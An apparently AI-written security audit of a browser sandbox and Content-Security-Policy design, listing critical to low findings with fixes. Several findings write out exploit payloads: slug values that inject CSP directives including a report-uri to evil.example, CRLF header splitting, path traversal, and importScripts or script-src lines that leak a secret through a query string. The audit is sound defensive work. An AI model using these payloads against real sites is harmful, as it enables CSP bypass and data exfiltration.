# Cold Audit #5A — Adversarial Browser Security & CES Sandbox Review

*Auditor: Cold Browser Security & CES Sandbox Red-Teamer (`e4de3945-5dac-4375-bbef-9b4e305cf5de`)*
*Strict quarantine respected: Zero files inside `local/linux-lab/audits/` were read. All findings come solely from the converged specs, executable `r0_ref/*` code, `server_v2_snippet.lua`, and `cesweb/src/*`.*

## 1. Overall Security Convergence Verdict

**Verdict: `6.5 / 10` — Block Slice 2 until Critical/High findings are closed.**

- **Blockers remaining:** **1 CRITICAL, 6 HIGH** (plus 6 MEDIUM, 3 LOW).
- The core Three-Plane architecture (`Outer Ring-0 Shell` → `Hidden connect-src 'none' Helper + blob: Worker` + `DOM Guest srcdoc`) and the `file_cache.js` quarantine-preserving CORS design are fundamentally sound. The blockers are concrete implementation/spec holes in `server_v2_snippet.lua`, `r0_ref/shell.js`, `r0_ref/worker_host.js`, and `r0_ref/guest.js` that directly break `connect-src 'none'`, framing isolation, cross-island isolation, and `#!` chain enforcement.

---

## 2. Concrete Findings

### CRITICAL

#### C1. Unvalidated `slug` interpolation into HTTP `Content-Security-Policy` `connect-src` (CSP bypass / header injection / WS path traversal)
- **Where:** `experiments/server_v2_snippet.lua:78-80`, `108`
- **Bug:** When `post.live_ws` is truthy, `slug` is concatenated raw into `connect-src` (`cfg.gateway_ws .. cfg.mount .. "/live/" .. slug`) and into `manifest.liveWs`.
- **Exploit payload:**
  - `slug = "x https: wss:"` → emits `connect-src https://host/p/cas/ wss://host/mount/live/x https: wss:` — **complete `connect-src` exfiltration bypass** (only a space needed, no semicolon).
  - `slug = "../../other-svc/ws"` → authorizes WebSocket access to arbitrary services on the gateway host.
  - `slug = "x; report-uri https://evil.example/csp"` → injects new CSP directives.
  - `slug = "x\r\nX-Evil: 1"` → CRLF header splitting if served outside `service_proxy.js`'s sanitizer.
- **Exact fix:** Validate `slug` strictly (`type(slug) == "string" and #slug >= 1 and #slug <= 128 and slug:match("^[a-zA-Z0-9_%-]+$") ~= nil`); fail closed (400 or omit `liveWs` and `connect-src` WS entry). Apply the same no-whitespace/no-semicolon/no-CTL URL validation to `cfg.gateway_http`, `cfg.gateway_ws`, `cfg.mount`, `cfg.r0_base`, and `cfg.owner_img_prefix`.

---

### HIGH

#### H1. CSP Level 3 query-string exfiltration bypasses `connect-src 'none'` in Plane 2 & Plane 3 (plus `/r0/` vs `/s/r0/v2/` mismatch)
- **Where:** `r0_ref/shell.js:200-206, 423-429`; `experiments/server_v2_snippet.lua:85`; `02-KERNEL-ABI-SPEC.md` §1
- **Bug:** Both inner `<meta>` CSPs allowlist script URLs (`${originBase}/r0/worker_host.js` and `${originBase}/r0/guest.js`). Under W3C CSP Level 3 §6.7.2.2, path-bearing host sources **ignore `?query` and `#fragment`** when matching URLs. Additionally, `shell.js` hardcodes `/r0/...` while `server_v2_snippet.lua:76,85` serves `/s/r0/v2/...` (and `manifest` never supplies `r0Base`), breaking Plane 2/3 boot on production `cesweb`.
- **Exploit payload:**
  - Inside Plane 2 (`blob:` Worker): `importScripts('https://ces.pubcom.org/s/r0/v2/worker_host.js?d=' + encodeURIComponent(secret))` (or dynamic `import(...)`).
  - Inside Plane 3 (`guest.js` DOM iframe): `<script src="https://ces.pubcom.org/s/r0/v2/guest.js?d=SECRET"></script>` (or `import(...)`).
  - Both satisfy `script-src` and issue live HTTP GETs carrying arbitrary data to gateway/Caddy logs, bypassing `connect-src 'none'`.
- **Exact fix:** Do not allowlist external URLs in Plane-2/Plane-3 `innerCsp`. Inline `worker_host.js` (1.7 KB) and `guest.js` (0.8 KB) inside `shell.js` (or embed verified bytes) and authorize them with per-frame `'nonce-<crypto-rand>'` or `'sha256-...'` hashes in both outer and inner `script-src` (dropping `worker_host.js`/`guest.js` URLs from `script-src` entirely, and dropping `blob:` from Plane-3 `guest.js`). Add `importScripts`/`import()`/`<script src>` `?exfil=` checks to `probe_egress`.

#### H2. Missing `frame-ancestors 'none'` and `X-Frame-Options: DENY` on living cells
- **Where:** `experiments/server_v2_snippet.lua:82-93` (compare line 71 on plain prose); `02-KERNEL-ABI-SPEC.md` §1; `cesweb/src/service_proxy.js:344`
- **Bug:** Plain prose emits `frame-ancestors 'none'`, but living cells omit it completely, and `cesweb` `service_proxy.js:344` only sets `X-Frame-Options: SAMEORIGIN`.
- **Exact fix:** Add `"frame-ancestors 'none'"` to living-cell CSP in both `server_v2_snippet.lua` and `02-KERNEL-ABI-SPEC.md` §1, and emit `X-Frame-Options: DENY`.

#### H3. Unauthenticated `postMessage` handshake + `{ once: true }` permanent bricking bug
- **Where:** `r0_ref/worker_host.js:113-129`; `r0_ref/guest.js:14-37`
- **Bug:** Neither iframe verifies `ev.source === window.parent` before accepting `init_worker_host` / `boot_guest_html` and capturing the `MessagePort`. Worse, `{ once: true }` unregisters the listener on the **first `message` event of any type** (even if the handler returns early).
- **Exact fix:** Remove `{ once: true }`, add `if (ev.source !== window.parent) return;`, and track `let booted = false; if (booted) return; booted = true;` only after validating `ev.data?.type`, `ev.ports?.length === 1`, and `ev.data.gatewayBase`. Call `window.removeEventListener('message', onInit)` after successful boot.

#### H4. Shared Worker realm contamination, missing `ev.data.id` check, and `code.length` engine-cache collision
- **Where:** `r0_ref/worker_host.js:13-19, 40-55, 64-76`
- **Bug:**
  1. `loadEngine` caches by `code.length` instead of verified SHA-256 digest.
  2. One single Tier-A `blob:` Worker realm is shared across all islands without clearing `self`/prototypes.
  3. `worker.onmessage` forwards `ev.data` verbatim without asserting `ev.data.id === job.msg.id` or validating response schema.
- **Exact fix:** Key engine cache by verified `engineSha256`. Spawn one confined Worker per distinct island CAS root (or pool only identical CAS roots, explicitly documenting trust boundaries). Assert `ev.data && typeof ev.data === 'object' && ev.data.id === job.msg.id`, whitelist response fields, and bind `const post = self.postMessage.bind(self)` before loading untrusted code.

#### H5. Unvalidated `originBase` in `f.srcdoc` HTML/CSP + `title_escaped` / `static_html` manifest-clobbering & Ring-0 bar hiding
- **Where:** `r0_ref/shell.js:84-85, 199-206, 335-336, 454-463`; `experiments/server_v2_snippet.lua:109-121`
- **Exact fix:** Validate `originBase` via `new URL(originBase)` requiring `originBase === u.origin` and `/^https?:\/\/[a-zA-Z0-9.\-:[\]]+$/` (https-only outside localhost), HTML-attribute-escape values interpolated into `srcdoc`, escape `post.title` inside `render_post_html` itself, strip `<style>` / `id="r0-*"` / `id="ces-manifest"` in `static_html`, avoid predictable `id="r0-bar"` + apply `!important` positioning, and guard `#ces-manifest` lookup to `<head>` / `script[type="application/json"]`.

#### H6. `resolveChain` ignores `chain.native` type and silently drops intermediate `#!` frames
- **Where:** `r0_ref/shell.js:407-416, 448-450`
- **Exact fix:** Enforce `chain.native === 'js'` for `kind: 'island'` and `chain.native === 'html'` with `frames.length === 1` for `kind: 'frame'`; fail closed with `E_CHAIN_SHAPE` / `E_NATIVE_MISMATCH` until multi-hop execution passes the full `tail: Frame[]`.

---

### MEDIUM

- **M1 (`r0_ref/shell.js:250-305, 430-433`):** `renderSafeNode` DoS via 500k `null`s / deep `[[[...]]]` arrays (no depth or visit cap), uncaught stack overflow bypassing `isl.faults++`, and `attrs.class` allowing `r0-diag` spoofing. Fix: `MAX_UI_DEPTH = 32`, `MAX_VISITS = MAX_UI_NODES * 2`, `try/catch` feeding `isl.faults++`, `u-` class prefix allowlist only.
- **M2 (`r0_ref/shell.js:352-360, 448-474, 490-493`):** `Kill` race spawns live iframes post-SIGKILL; `mountDomFrame` `doneP` has no timeout and never closes `ch.port1`.
- **M3 (`server_v2_snippet.lua:25-51, 78, 103-111`):** `render_post_html` doesn't enforce `validate_compiled_meta`; missing `type(...) == "table"` checks; duplicate/reserved `sl.id` allowed; `init_state` dropped; `"false"` string truthy on `post.live_ws`.
- **M4 (`worker_host.js:44-45, 125-126`; `shell.js:123-126, 166`):** `undefined` state interpolation into `vm.run`, unbounded job queue, missing `AbortController` fetch timeout and aggregate CAS RAM cap (24–32 MiB).
- **M5 (`13-CESWEB-SERVER-AND-AI-RESIDENTS.md`, `cesweb/src/server.js:76-170`):** Quarantined `/p/cas/<64-hex>` `404` responses from `sendStaticError` omit `ACA-Origin: *`, turning `fetch()` into `TypeError` (`E_CAS_NET`) instead of `E_CAS_HTTP_404`. Also `/s/r0/v2/` needs `ACA-Origin: *` to support SRI (`integrity=` + `crossorigin="anonymous"`).
- **M6 (`r0_ref/guest.js:8-12`, `shell.js:206, 463`):** Verify `window[k] === undefined` post-freeze (including `RTCIceTransport`, `RTCIceCandidate`, `RTCSessionDescription`), add `base-uri 'none'; form-action 'none'` + `<meta http-equiv="x-dns-prefetch-control" content="off">` inside `srcdoc`.

### LOW
- **L1:** Add `redirect: 'error'` to `fetchCas`; strip `window.__KERNEL_V2__` in prod.
- **L2:** Skip non-JS `<script type="application/json">` in `guest.js`; fix `MAX_SHEBANG_DEPTH` off-by-one; validate `owner_img_prefix`; drop `worker-src blob:` on `#!html`-only cells.
- **L3:** Document `progws.js` `Origin: null` auth discipline; reset `isl.faults` on clean success or document 3-fault policy.
